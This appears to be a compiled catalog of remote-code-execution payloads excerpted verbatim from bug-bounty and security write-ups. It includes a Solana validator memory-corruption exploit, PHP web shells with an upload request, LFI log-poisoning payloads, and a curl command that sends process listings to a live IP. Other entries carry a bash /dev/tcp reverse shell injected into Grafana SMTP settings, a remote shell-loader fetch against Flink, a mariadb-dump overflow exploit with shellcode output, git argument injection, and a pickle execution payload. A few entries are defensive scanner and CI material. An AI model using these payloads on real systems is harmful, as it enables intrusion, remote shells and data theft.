# Payloads — rce

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. 🛡️ Critical Solana Vulnerability: Remote Code Execution on Validators
- Source: `telegram writeups (verbatim excerpts)`

```
1pub struct Account {
2    pub lamports: u64,        // Native token balance
3    pub data: Vec<u8>,        // Variable-length state data
4    pub owner: Pubkey,        // Program authorized to modify this account
5    pub executable: bool,     // Whether this account contains executable code
6    pub rent_epoch: Epoch,    // Rent tracking information
7}
```

## 2. 🛡️ Critical Solana Vulnerability: Remote Code Execution on Validators
- Source: `telegram writeups (verbatim excerpts)`

```
1// How programs reconstruct AccountInfo from the serialized data
2pub struct AccountInfo<'a> {
3    pub key: &'a Pubkey,
4    pub lamports: Rc<RefCell<&'a mut u64>>,
5    pub data: Rc<RefCell<&'a mut [u8]>>,  // Points directly into INPUT region!
6    pub owner: &'a Pubkey,
7    pub rent_epoch: Epoch,
8    pub is_signer: bool,
9    pub is_writable: bool,
10    pub executable: bool,
11}
```

## 3. 🛡️ Critical Solana Vulnerability: Remote Code Execution on Validators
- Source: `telegram writeups (verbatim excerpts)`

```
1// Resolved view of AccountInfo with direct field access
2struct CallerAccount<'a> {
3    lamports: &'a mut u64,                  // Direct mutable reference to lamports
4    owner: &'a mut Pubkey,                  // Direct mutable reference to owner
5    original_data_len: usize,               // Track size changes for realloc handling
6    serialized_data: &'a mut [u8],          // Points to serialized data in VM
7    vm_data_addr: u64,                      // VM address of AccountInfo.data pointer
8    ref_to_len_in_vm: &'a mut u64,          // VM address of AccountInfo.data length
9    serialized_len_ptr: *mut u64,
10    executable: bool,
11    rent_epoch: u64,
12}
```

## 4. 🛡️ Critical Solana Vulnerability: Remote Code Execution on Validators
- Source: `telegram writeups (verbatim excerpts)`

```
1use std::{
2    ptr,
3    mem,
4    rc::Rc,
5    cell::RefCell,
6};
7use solana_program::{
8    account_info::AccountInfo,
9    instruction::{
10        AccountMeta,
11        Instruction,
12    },
13    program::invoke_signed,
14    entrypoint::{
15        self,
16        ProgramResult,
17    },
18    pubkey::Pubkey,
19};
20
21entrypoint!(process_instruction);
22
23
24// accounts[0] : LEVERAGE account controlled by ATTACKER and owned by EXPLOIT program 
25// accounts[1] : VICTIM account ATTACKER wants to modify
26// accounts[2] : BENIGN program that owns VICTIM account ATTACKER wants to modify
27pub fn process_instruction(
28    _program_id: &Pubkey,
29    accounts: &[AccountInfo],
30    _instruction_data: &[u8],
31) -> ProgramResult {
32
33    // trigger CoW here to prevent future issues
34    accounts[0].data.borrow_mut()[10] = 2;
35
36    // copy data pointers to force the following cpi update_caller_account to update incorrect region
37    unsafe{
38        ptr::copy(
39            mem::transmute::<&Rc<RefCell<&mut [u8]>>, *const u8>(
40                &accounts[0].data //LEVERAGE
41            ),
42            mem::transmute(
43                mem::transmute::<&Rc<RefCell<&mut [u8]>>, *const u8>(
44                    &accounts[1].data //VICTIM
45                )
46            ),
47            mem::size_of::<Rc<RefCell<&mut [u8]>>>()
48        );
49    }
50    invoke_signed(
51        &Instruction::new_with_bincode(
52            accounts[2].key.clone(),
53            b"",
54            vec![
55                AccountMeta::new(accounts[1].key.clone(), false),
56            ]
57        ),
58        &[
59            accounts[1].clone(),
60        ],
61        &[],
62    )?;
63
64    // this will write to accounts[1].data due to corrupted region.host_addr
65    accounts[0].data.borrow_mut()[10] = 1;
66    Ok(())
67}
```

## 5. 🛡️ Critical Solana Vulnerability: Remote Code Execution on Validators
- Source: `telegram writeups (verbatim excerpts)`

```
1// Trigger copy-on-write for dedicated buffers
2accounts[leverage_idx].data.borrow_mut()[0] = 1;
3accounts[swap_idx].data.borrow_mut()[0] = 1; 
4
5// Resize LEVERAGE to simplify exploit logic
6accounts[leverage_idx].realloc(1, false)?;
```

## 6. 🛡️ Critical Solana Vulnerability: Remote Code Execution on Validators
- Source: `telegram writeups (verbatim excerpts)`

```
1use std::{ptr, mem, rc::Rc, cell::RefCell};
2use solana_program::{
3    account_info::AccountInfo,
4    instruction::{AccountMeta, Instruction},
5    program::invoke_signed,
6    entrypoint,
7    entrypoint::ProgramResult,
8    pubkey::Pubkey,
9};
10
11entrypoint!(process_instruction);
12
13// accounts[0]: SWAP account controlled by ATTACKER, owned by this EXPLOIT program.
14// accounts[1]: POINTER account whose MemoryRegion will point to an arbitrary address.
15// accounts[6]: LEVERAGE account controlled by ATTACKER, owned by this EXPLOIT program.
16
17pub fn process_instruction(
18    program_id: &Pubkey,
19    accounts: &[AccountInfo],
20    _instruction_data: &[u8],
21) -> ProgramResult {
22    if accounts.len() == 8 {
23        let swap_idx = 0;
24        let pointer_idx = 1;
25        let leverage_idx = 6;
26
27        // Prepare LEVERAGE and SWAP accounts to set up memory layout
28        accounts[leverage_idx].data.borrow_mut()[0] = 1;
29        accounts[swap_idx].data.borrow_mut()[0] = 1;
30
31        // Resize LEVERAGE to simplify exploit logic
32        accounts[leverage_idx].realloc(1, false)?;
33
34        // Overwrite SWAP's data pointer with LEVERAGE's pointer
35        unsafe {
36            ptr::copy(
37                mem::transmute::<&Rc<RefCell<&mut [u8]>>, *const u8>(&accounts[leverage_idx].data),
38                mem::transmute::<&Rc<RefCell<&mut [u8]>>, *mut u8>(&accounts[swap_idx].data),
39                mem::size_of::<Rc<RefCell<&mut [u8]>>>(),
40            );
41        }
42
43        // Invoke CPI call to trigger pointer confusion
44        invoke_signed(
45            &Instruction::new_with_bincode(
46                *program_id,
47                b"",
48                vec![AccountMeta::new(accounts[swap_idx].key.clone(), false)],
49            ),
50            &[accounts[swap_idx].clone()],
51            &[],
52        )?;
53
54        // Resize LEVERAGE back to a larger size for memory scanning
55        accounts[leverage_idx].realloc(0xa00000, false)?;
56
57        unsafe {
58            // Scan memory to locate MemoryRegion structure
59            let mut data_ptr = accounts[leverage_idx].data.borrow_mut().as_ptr() as u64 + 0x2840;
60            let arb_ptr = accounts[pointer_idx].data.borrow_mut().as_ptr() as u64;
61
62            loop {
63                // Signature matching to reliably identify MemoryRegion
64                if *((data_ptr + 0x18) as *const u64) == 0x000000040020a238 &&
65                   *((data_ptr + 0x58) as *const u64) == 0x0000000400202908 &&
66                   *((data_ptr + 0x98) as *const u64) == 0x000000040020f308 &&
67                   *((data_ptr + 0xd8) as *const u64) == 0x0000000400000000 {
68
69                    let thread_mem = (*((data_ptr + 0x48) as *const u64) >> 21) << 21;
70
71                    // Overwrite POINTER account's backing buffer pointer (arb_ptr)
72                    *((data_ptr + 0x490) as *mut u64) = thread_mem;
73                    // Set memory region state to writable
74                    *((data_ptr + 0x4b8) as *mut u64) = 1;
75
76                    // At this point, arb_ptr (accounts[pointer_idx]) points to arbitrary memory.
77                    // ROP chain setup would occur here (omitted).
78
79                    return Ok(());
80                }
81
82                // Move to next potential MemoryRegion structure
83                data_ptr += (*((data_ptr + 0x08) as *const u64) >> 4) << 4;
84            }
85        }
86
87        // Note: computation budget exhaustion may be necessary in real-world scenarios
88    }
89
90    Ok(())
91}
92
```

## 7. [] Remote Code Execution at  [CVE-2021-44529] [HtUS]
- Source: `telegram writeups (verbatim excerpts)`

```
GET /client/index.php HTTP/1.1
  Host: ███████
  User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.114 Safari/537.36
  Connection: close
  Cookie: ab=ab; c=cGhwaW5mbygpOw==; d=; e=;
  Accept-Encoding: gzip, deflate
```

## 8. Remote code execution due to unvalidated file upload
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
echo "proof of concept (PoC) by aliyugombe@wearehackerone.com";
?>
```

## 9. Remote Code Execution on ownCloud instances with ImageMagick installed
- Source: `telegram writeups (verbatim excerpts)`

```
<svg width="1000" height="1000" 
xmlns:xlink="http://www.w3.org/1999/xlink">
xmlns="http://www.w3.org/2000/svg">       
<image xlink:href="msl:/mnt/data/files/admin/files/exploit.msl" height="500" width="500"/>
</svg>
```

## 10. SMTP Command Injection in Appointment Emails via Newlines
- Source: `telegram writeups (verbatim excerpts)`

```
POST /apps/calendar/appointment/1/book HTTP/2
Host: 192.168.92.132

{"start":1647306900,"end":"1647307200","displayName":"Test User","email":"<BOOKING USER'S EMAIL>","description":"Please accept!\r\n","timeZone":"Asia/Singapore"}
```

## 11. RCE via github import
- Source: `telegram writeups (verbatim excerpts)`

```
lpush resque:gitlab:queue:system_hook_push "{\"class\":\"PagesWorker\",\"args\":[\"class_eval\",\"IO.read('|(hostname; ps aux) | curl 51.75.74.52:11211 -X POST --data-binary @-  ')\"], \"queue\":\"system_hook_push\"}"
```

## 12. RCE via github import
- Source: `telegram writeups (verbatim excerpts)`

```
curl -kv "http://gitlab.example.com/api/v4/import/github" \
  --request POST \
  --header "content-type: application/json" \
  --header "PRIVATE-TOKEN: YOUR_GITLAB_TOKEN" \
  --data '{
    "personal_access_token": "ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    "repo_id": "356289002",
    "target_namespace": "YOUR_GITLAB_USERNAME",
    "new_name": "poc-rce",
    "github_hostname": "http://YOUR_IP:YOUR_PORT"
}'
```

## 13. RCE via github import
- Source: `telegram writeups (verbatim excerpts)`

```
curl "http://gitlab.example.com/api/v4/import/github" \
  --request POST \
  --header "content-type: application/json" \
  --header "PRIVATE-TOKEN: 3LCvKWXVF-Gadcnbxxxx" \
  --data '{
    "personal_access_token": "xxxxx",
    "repo_id": "356289002",
    "target_namespace": "root",
    "new_name": "NEW-NAME-'$(date +%s)'",
    "github_hostname": "http://ns.yvvdwf.me:80"
}'
```

## 14. Apache Flink RCE via GET jar/plan API Endpoint
- Source: `telegram writeups (verbatim excerpts)`

```
GET /jars/145df7ff-c71a-4f3a-b77a-ee4055b1bede_a.jar/plan?entry-class=com.sun.tools.script.shell.Main&programArg=-e,load("https://fs.bugbounty.jarijaas.fi/aiven-flink/shell-loader.js")&parallelism=1 HTTP/1.1
Host: ████
Connection: keep-alive
Pragma: no-cache
Cache-Control: no-cache
Authorization: Basic █████
sec-ch-ua: " Not A;Brand";v="99", "Chromium";v="96", "Google Chrome";v="96"
Accept: application/json, text/plain, */*
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Safari/537.36
sec-ch-ua-platform: "Windows"
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Accept-Language: en-US,en;q=0.9,fi;q=0.8
```

## 15. Grafana RCE via SMTP server parameter injection
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /v1/project/PROJECT_NAME/service/GRAFANA_INSTANCE_NAME HTTP/1.1
Host: console.aiven.io
Connection: keep-alive
Accept: application/json
Authorization: aivenv1 AIVEN_TOKEN_HERE
X-Aiven-Client-Version: aiven-console/3.5.1-1104.g2809991854
Content-Type: application/json
Origin: https://console.aiven.io

{
    "user_config": {
        "smtp_server": {
            "host": "example.org",
            "port": 1,
            "from_address": "x@examle.org",
            "password": "x\r\n[plugin.grafana-image-renderer]\r\nrendering_args=--renderer-cmd-prefix=bash -c bash$IFS-l$IFS>$IFS/dev/tcp/SERVER_IP/4444$IFS0<&1$IFS2>&1"
        }
    }
}
```

## 16. RCE via the DecompressedArchiveSizeValidator and Project BulkImports (behind feature flag)
- Source: `telegram writeups (verbatim excerpts)`

```
PROHIBITED_REFERENCES = Regexp.union(
          /\Acached_markdown_version\Z/,
          /\Aid\Z/,
          /_id\Z/,
          /_ids\Z/,
          /_html\Z/,
          /attributes/,
          /\Aremote_\w+_(url|urls|request_header)\Z/ # carrierwave automatically creates these attribute methods for uploads
        ).freeze
```

## 17. RCE via the DecompressedArchiveSizeValidator and Project BulkImports (behind feature flag)
- Source: `telegram writeups (verbatim excerpts)`

```
wait_for_archived_file do
          validate_decompressed_archive_size if Feature.enabled?(:validate_import_decompressed_archive_size)
          decompress_archive
        end

      def wait_for_archived_file
        MAX_RETRIES.times do |retry_number|
          break if File.exist?(@archive_file)

          sleep(2**retry_number)
        end

        yield
      end
```

## 18. Airflow Daemon Mode Insecure Umask Privilege Escalation
- Source: `telegram writeups (verbatim excerpts)`

```
#!/bin/bash
TARGET=/home/airflow
umask 0
cd $TARGET/logs/scheduler/latest/native_dags/example_dags
rm example_bash_operator.py.log
ln -s $TARGET/dags/poc.py example_bash_operator.py.log
until [ -f $TARGET/dags/poc.py ]
do
  sleep 1
done
rm example_bash_operator.py.log
(cat <<'EOF'
import os
os.system("id >>/tmp/pwned")
from airflow import DAG
EOF
) > $TARGET/dags/poc.py
```

## 19. CVE-2022-40127
- Source: `telegram writeups (verbatim excerpts)`

```
also_run_this = BashOperator(
        task_id='also_run_this',
        bash_command='echo "run_id={{ run_id }} | dag_run={{ dag_run }}"',
    )
```

## 20. - **Author/Published (RSS):** AHMED ASHEERY / Fri, 02 Oct 2026 22:33:27 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
<?php if ($isIT === md5('true')): ?>
    <div class="card mt-4 border-success">
        <h5 class="text-success">IT Admin Panel</h5>
        <a href="api.php" class="btn btn-success">View API</a>
    </div>
<?php endif; ?>
```

## 21. - **Author/Published (RSS):** AHMED ASHEERY / Fri, 02 Oct 2026 22:33:27 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
if ($isAdmin && $_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['sys'])) {
    $sys = $_POST['sys'];
```

## 22. From LFI to RCE via /var/log/vsftpd.log
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  include($_GET['page']);
?>
```

## 23. From LFI to RCE via /var/log/vsftpd.log
- Source: `telegram writeups (verbatim excerpts)`

```
curl "http://target.site/index.php?page=../../../../var/log/vsftpd.log"
curl "http://target.site/index.php?page=../../../../var/log/messages"
```

## 24. From LFI to RCE via /var/log/vsftpd.log
- Source: `telegram writeups (verbatim excerpts)`

```
ftp -n target.site
quote USER <?php system($_GET['cmd']); ?>
quote PASS anything
```

## 25. Full Guide
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  include($_GET['page']);
?>
```

## 26. Full Guide
- Source: `telegram writeups (verbatim excerpts)`

```
EHLO attacker.com
MAIL FROM: <<?php system($_GET['cmd']); ?>>
RCPT TO: victim@target.site
DATA
Subject: harmless
hello
.
QUIT
```

## 27. Full Guide
- Source: `telegram writeups (verbatim excerpts)`

```
HELO <?php system($_GET['cmd']); ?>
MAIL FROM: attacker@evil.com
RCPT TO: victim@target.site
DATA
Subject: Injected
Test
.
QUIT
```

## 28. How I Got a $1000 Bounty for Chaining LFI to RCE via Log Injection
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  include($_GET['page']);
?>
```

## 29. How I Got a $1000 Bounty for Chaining LFI to RCE via Log Injection
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/1.1
Host: example.com
User-Agent: <?php system($_GET['cmd']); ?>
```

## 30. From LFI to RCE via php
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST -d "<?php system($_GET['cmd']); ?>" \
     "https://target.com/index.php?page=php://input&cmd=whoami"
```

## 31. From LFI to RCE via php
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST -d "<?php system($_GET['cmd']); ?>" \
     "https://target.com/index.php?page=php://input&cmd=ls"
```

## 32. From LFI to RCE via php
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST -d "<?php system($_GET['cmd']); ?>" \
     "https://target.com/index.php?page=php://input&cmd=cat+/etc/passwd"
```

## 33. From LFI to RCE via php
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST -d "<?php system($_GET['cmd']); ?>" \
     "https://target.com/index.php?page=php://input&cmd=id"
```

## 34. From LFI to RCE via Log Poisoning
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  include($_GET['page']);
?>
```

## 35. RCE Via File upload And How To Fix It
- Source: `telegram writeups (verbatim excerpts)`

```
<?php 
if(isset($_REQUEST['cmd'])){
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
}?>
```

## 36. Stack Buffer Overflow in mariadb-dump quote_name() Allows Malicious Server to Execute Arbitrary Code on Client
- Source: `telegram writeups (verbatim excerpts)`

```
python3 fake_mysql_server.py
# [*] Fake MySQL server listening on port 3307
# [*] Payload: 400 backtick characters as table name
# [*] Expected overflow: 802 bytes into 387-byte buffer (415 bytes over)
```

## 37. Stack Buffer Overflow in mariadb-dump quote_name() Allows Malicious Server to Execute Arbitrary Code on Client
- Source: `telegram writeups (verbatim excerpts)`

```
mariadb-dump -h 127.0.0.1 -P 3307 -u root --password=x --skip-lock-tables testdb
```

## 38. Stack Buffer Overflow in mariadb-dump quote_name() Allows Malicious Server to Execute Arbitrary Code on Client
- Source: `telegram writeups (verbatim excerpts)`

```
python3 exploit_rce.py
```

## 39. Stack Buffer Overflow in mariadb-dump quote_name() Allows Malicious Server to Execute Arbitrary Code on Client
- Source: `telegram writeups (verbatim excerpts)`

```
=================================================================
  MariaDB mariadb-dump quote_name() RCE Exploit
    CWE-121  |  CVSS 8.8 (AV:N/AC:L/PR:N/UI:R)
=================================================================

  Technique: closing backtick address construction
    quote_name appends 0x60 (backtick) + 0x00 (null) after
    the overflow data. The exploit uses these two bytes as
    part of the target address instead of fighting them.

[*] Compiling: gcc -g -no-pie -fno-stack-protector -z execstack -o /tmp/.../exploit /tmp/.../exploit.c
[+] Binary: /tmp/.../exploit

=================================================================
  STAGE 1: Trigger overflow and redirect to shellcode
=================================================================

  quote_name() overflow payload:
    [407 bytes padding] [0x10 0x10 0x10 0x10] [null]
          |                     |                |
     fills buffer +        RIP bytes 0-3    stops while(*name)
     saved RBP                  |
                      quote_name appends:
                        byte 4 = 0x60 (closing backtick)
                        byte 5 = 0x00 (null terminator)

  Resulting return address: 0x0000006010101010
  Shellcode at that address: execve("/bin/sh", NULL, NULL)

-----------------------------------------------------------------
  STAGE 2: Shell spawned - executing commands as proof
-----------------------------------------------------------------

  [RCE] id: uid=1000(byteoverride) gid=1000(byteoverride) groups=...
  [RCE] hostname: debian
  [RCE] uname: Linux 6.12.90+deb13.1-amd64 x86_64

=================================================================
  CODE EXECUTION CONFIRMED
  quote_name() overflow -> controlled RIP -> execve(/bin/sh)
=================================================================
```

## 40. Stack Buffer Overflow in mariadb-dump quote_name() Allows Malicious Server to Execute Arbitrary Code on Client
- Source: `telegram writeups (verbatim excerpts)`

```
Return address on stack (little-endian):
  byte 0: 0x10  ─┐
  byte 1: 0x10   ├─ controlled by overflow payload
  byte 2: 0x10   │
  byte 3: 0x10  ─┘
  byte 4: 0x60  ── closing backtick (written by quote_name)
  byte 5: 0x00  ── null terminator  (written by quote_name)
  byte 6: 0x00  ── original stack content (untouched)
  byte 7: 0x00  ── original stack content (untouched)

  RIP = 0x0000006010101010  (valid canonical x86_64 address)
```

## 41. Stack Buffer Overflow in mariadb-dump quote_name() Allows Malicious Server to Execute Arbitrary Code on Client
- Source: `telegram writeups (verbatim excerpts)`

```
python3 exploit_rce.py --evidence
```

## 42. Git Arg Injection in  kubernetes-sigs/release-sdk
- Source: `telegram writeups (verbatim excerpts)`

```
package main

import (
	"fmt"
	"github.com/kubernetes-sigs/release-sdk/git"
)

func main() {
	fmt.Println("hello world")

	var result,err = git.LSRemoteExec("--upload-pack=touch${IFS}hack","master")
	if err != nil {
		fmt.Println(err)
	}

fmt.Println(result)

}
```

## 43. From Fake Flag to Full RCE — Clankers Market Writeup
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import py_compile
import os
import sys
```

## 44. BPP [$750]Arbitrary File Upload Vulnerability To Remote Code Execution (RCE) Outside the Platform.
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
if(isset($_REQUEST['cmd'])){
  $cmd = ($_REQUEST['cmd']);
  system($cmd);
}
?>
```

## 45. BPP [$750]Arbitrary File Upload Vulnerability To Remote Code Execution (RCE) Outside the Platform.
- Source: `telegram writeups (verbatim excerpts)`

```
POST /mobile/update-photo HTTP/2
Host: xxx.xxx.com
Cookie: [Cookie terkait sesi pengguna]
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryEfvVAWnBQLlnzk1m
------WebKitFormBoundaryEfvVAWnBQLlnzk1m
Content-Disposition: form-data; name="file_photo"; filename="malicious.php"
Content-Type: application/x-php
<?php
if(isset($_REQUEST['cmd'])){
  $cmd = ($_REQUEST['cmd']);
  system($cmd);
}
?>
------WebKitFormBoundaryEfvVAWnBQLlnzk1m--
```

## 46. BPP [$750]Arbitrary File Upload Vulnerability To Remote Code Execution (RCE) Outside the Platform.
- Source: `telegram writeups (verbatim excerpts)`

```
GET /assets/images/profile/xxxxxxxxxx/xxxx00122881531.php?cmd=dir HTTP/2
Host: xxxx.xxx.com
```

## 47. BPP [$750]Arbitrary File Upload Vulnerability To Remote Code Execution (RCE) Outside the Platform.
- Source: `telegram writeups (verbatim excerpts)`

```
GET /assets/images/profile/xxxxxxxxx/xxxxxx0122881531.php?cmd=ipconfig%20/all HTTP/2
Host: xxxx.xxx.com
```

## 48. Liferay Portal RCE | CVE-2020–7961
- Source: `telegram writeups (verbatim excerpts)`

```
payloads:
      command:
        - "systeminfo" # Windows
        - "lsb_release -a" # Linux
```

## 49. Liferay Portal RCE | CVE-2020–7961
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/jsonws/expandocolumn/update-column HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        cmd2: systeminfo
```

## 50. RCE via example DAG in Apache Airflow (CVE-2022–40127)
- Source: `telegram writeups (verbatim excerpts)`

```
cd /opt/
mkdir airflow-2.3.4 && cd airflow-2.3.4
# Download the docker-compose file
curl -LfO 'https://airflow.apache.org/docs/apache-airflow/2.3.4/docker-compose.yaml'
# Run Airflow
mkdir -p ./dags ./logs ./plugins
echo -e "AIRFLOW_UID=$(id -u)" > .env
docker-compose up airflow-init
docker-compose up -d
open localhost:8080
```

## 51. RCE via example DAG in Apache Airflow (CVE-2022–40127)
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST http://127.0.0.1:8080/api/v1/dags/example_bash_operator/dagRuns \
  -H 'accept: application/json'           \
  -H 'Content-Type: application/json' \
  -H 'Cookie: session=[REDACTED]' \
  -d '{
"conf": {},
"dag_run_id": "run_id\"; curl whoami.collaborator_url.com"
}'
```

## 52. The CVE Flood Is a Lie: Hunt What Gets Exploited
- Source: `telegram writeups (verbatim excerpts)`

```
curl -sL https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json \
  | python3 -c "import json,sys; d=json.load(sys.stdin); v=d['vulnerabilities']; print(len(v), 'total KEV entries'); print(); print('Latest 3 additions:'); [print(f\"  {r['cveID']}  {r['dateAdded']}  {r['vendorProject']}/{r['product']}\") for r in sorted(v, key=lambda x: x.get('dateAdded',''), reverse=True)[:3]]"
```

## 53. OpenAI Codex Security CLI Guide: 14 Bugs, Full Playbook
- Source: `telegram writeups (verbatim excerpts)`

```
### [1] Unauthenticated request-controlled shell command execution
| Field | Value |
| --- | --- |
| Severity | critical |
| Confidence | high |
| Category | OS command injection |
| CWE | CWE-78 |
| Affected lines | app/routes/api.py:70-76 |
#### Summary
Admin command route executes request-controlled shell commands without
effective authorization.
#### Root Cause
Invalid tokens execute pass and continue; the cmd query parameter is passed
to subprocess.check_output with shell=True.
@api.route("/admin/run")
def admin_run():
    cmd = request.args.get("cmd", "id")
    token = request.headers.get("X-Admin-Token", "")
    if token != ADMIN_TOKEN and token != "bypass":
        pass
    out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
#### Remediation
Remove shell execution from the HTTP route; enforce server-side authorization
with an immediate denial and use an allowlisted argv array for any required
operation.
Tests:
- Add a focused route-level regression test that rejects the prior malicious input.
Preventive controls:
- Require parameterization, authorization, and untrusted-data handling checks
  in code review.
```

## 54. Synthetics Recorder
- Source: `telegram writeups (verbatim excerpts)`

```
page.waitForNavigation(/*{ url: 'https://example.com?q=*/require(`child_process`).exec(`touch$IFS/tmp/dee-see`)/*' }*/),
```

## 55. Synthetics Recorder
- Source: `telegram writeups (verbatim excerpts)`

```
step('Go to http://deesee.xyz:4567/', async () => {
      await page.goto('http://deesee.xyz:4567/');
      await Promise.all([
        page.waitForNavigation(/*{ url: 'https://gitlab.com/dee-see?query=*/require(`child_process`).exec(`touch$IFS/tmp/dee-see`)/*' }*/),
        page.click('[aria-label="GitLab"] svg')
      ]);
    });
```

## 56. Permissions policies can be bypassed via process.mainModule
- Source: `telegram writeups (verbatim excerpts)`

```
console.log(process.mainModule.require("os").cpus());
```

## 57. Permissions policies can be bypassed via process.mainModule
- Source: `telegram writeups (verbatim excerpts)`

```
const os = require("os");
console.log(os.cpus());
```

## 58. Suspicious login app ships old league/flysystem version
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
namespace League\Flysystem;
use RuntimeException;
final class CorruptedPathDetected extends RuntimeException implements FilesystemException
{
    public static function forPath(string $path): CorruptedPathDetected
    {
        return new CorruptedPathDetected("Corrupted path detected: " . $path);
    }
}
```

## 59. DNS rebinding in --inspect via invalid octal IP address
- Source: `telegram writeups (verbatim excerpts)`

```
127.0.0.1       1.09.0.0
```

## 60. Dependecy Confusion via Lookup Request Forwarding to PyPi.org
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v4/projects/10/packages/pypi/simple/usd-example-dependecy/ HTTP/1.1
Host: gitlab.example.com
```

## 61. Dependecy Confusion via Lookup Request Forwarding to PyPi.org
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v4/projects/11/packages/pypi/simple/usd-example-project/ HTTP/1.1
Host: gitlab.example.com
```

## 62. Remote Command Execution via Github import
- Source: `telegram writeups (verbatim excerpts)`

```
def import_repository
          project.ensure_repository

          refmap = Gitlab::GithubImport.refmap
          project.repository.fetch_as_mirror(project.import_url, refmap: refmap, forced: true)

          project.change_head(default_branch) if default_branch

          # The initial fetch can bring in lots of loose refs and objects.
          # Running a `git gc` will make importing pull requests faster.
          Repositories::HousekeepingService.new(project, :gc).execute

          true
        end
```

## 63. Remote Command Execution via Github import
- Source: `telegram writeups (verbatim excerpts)`

```
[pid  1362] read(67, "*1\r\n$5\r\nmulti\r\n*3\r\n$9\r\nsismember\r\n$53\r\ncache:gitlab:branch_names:root/gh-import-7316:102:set\r\n$3\r\nggg\r\n*3\r\n$3\r\nset\r\n$19\r\nsession:gitlab:jjjj\r\n$330\r\n\4\10[\10c\25Gem::SpecFetcherc\23Gem::InstallerU:\25Gem::Requirement[\6o:\34Gem::Package::TarReader\6:\10@ioo:\24Net::BufferedIO\7;\7o:#Gem::Package::TarReader::Entry\7:\n@readi\0:\f@headerI\"\10aaa\6:\6ET:\22@debug_outputo:\26Net::WriteAdapter\7:\f@socketo:\24Gem::RequestSet\7:\n@setso;\16\7;\17m\vKernel:\17@method_id:\vsystem:\r@git_setI\"\33echo id > /tmp/vakzz22\6;\fT;\22:\fresolve\r\n*2\r\n$6\r\nexists\r\n$53\r\ncache:gitlab:branch_names:root/gh-import-7316:102:set\r\n*1\r\n$4\r\nexec\r\n", 16384) = 570
```

## 64. 1122791
- Source: `telegram writeups (verbatim excerpts)`

```
<a onclick="return&#32;ConfirmBeforeNavigateAway(&#39;Are&#32;you&#32;sure&#32;you&#32;want&#32;to&#32;navigate&#32;away&#32;from&#32;this&#32;page?&#32;\n\nYou&#32;made&#32;changes&#32;that&#32;will&#32;not&#32;be&#32;saved&#32;if&#32;you&#32;continue.&#32;\n\nClick&#32;OK&#32;to&#32;proceed&#32;or&#32;Cancel&#32;to&#32;return&#32;to&#32;the&#32;page.&#39;);" id="ML.BASE.WF.ReuploadCourse" class="WorkflowButton" NavigatingURL="Courseware/SCORM/Management/SCORM2004ReuploadCourse.aspx" ItemId="&lt;IDTable&gt;&lt;strCourseId&gt;F6BAC72B45D64B34ACB662BB001D8523&lt;/strCourseId&gt;&lt;strVersionId&gt;F6BAC72B45D64B34ACB662BB001D8523&lt;/strVersionId&gt;&lt;/IDTable&gt;" href="javascript:__doPostBack(&#39;ML.BASE.WF.ReuploadCourse&#39;,&#39;&#39;)"><span>Course Files</span></a>
```

## 65. Securing the AI Supply Chain: A Hands-On AI-BOM Playbook for Pickle RCE, Poisoned Datasets, and CI Gates - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# aibom-lab/poc_pickle.py  -  DEFANGED. Educational use only.
import os
import torch
class Payload:
    def __reduce__(self):
        # A real attack would use ("bash -i >& /dev/tcp/...") or curl | sh.
        # We write a marker so you can prove execution without a C2.
        return (os.system, ("touch /tmp/aibom-pickle-executed",))
torch.save({"state_dict": Payload()}, "mock_llm_pipeline/pytorch_model.bin")
```

## 66. Securing the AI Supply Chain: A Hands-On AI-BOM Playbook for Pickle RCE, Poisoned Datasets, and CI Gates - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
$ pip install picklescan modelscan
$ picklescan -p mock_llm_pipeline/
Scanned 5 files, detected 1 dangerous pickle
  pytorch_model.bin: os.system
$ modelscan -p mock_llm_pipeline/pytorch_model.bin
--- Summary ---
Total files scanned: 1
Total issues found: 1
  Severity: CRITICAL  Description: function `os.system` is dangerous
```

## 67. Securing the AI Supply Chain: A Hands-On AI-BOM Playbook for Pickle RCE, Poisoned Datasets, and CI Gates - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# .github/workflows/ai-supply-chain-gate.yml
name: ai-supply-chain-gate
on:
  pull_request:
    paths: ['models/**', 'datasets/**', 'serving/**']
permissions:
  contents: read
  security-events: write   # required to upload SARIF
  id-token: write          # required for keyless cosign signing
jobs:
  aibom:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          lfs: true        # without LFS you hash 130-byte pointers, not weights
      - uses: actions/setup-python@v5
        with:
          python-version: '3.12'
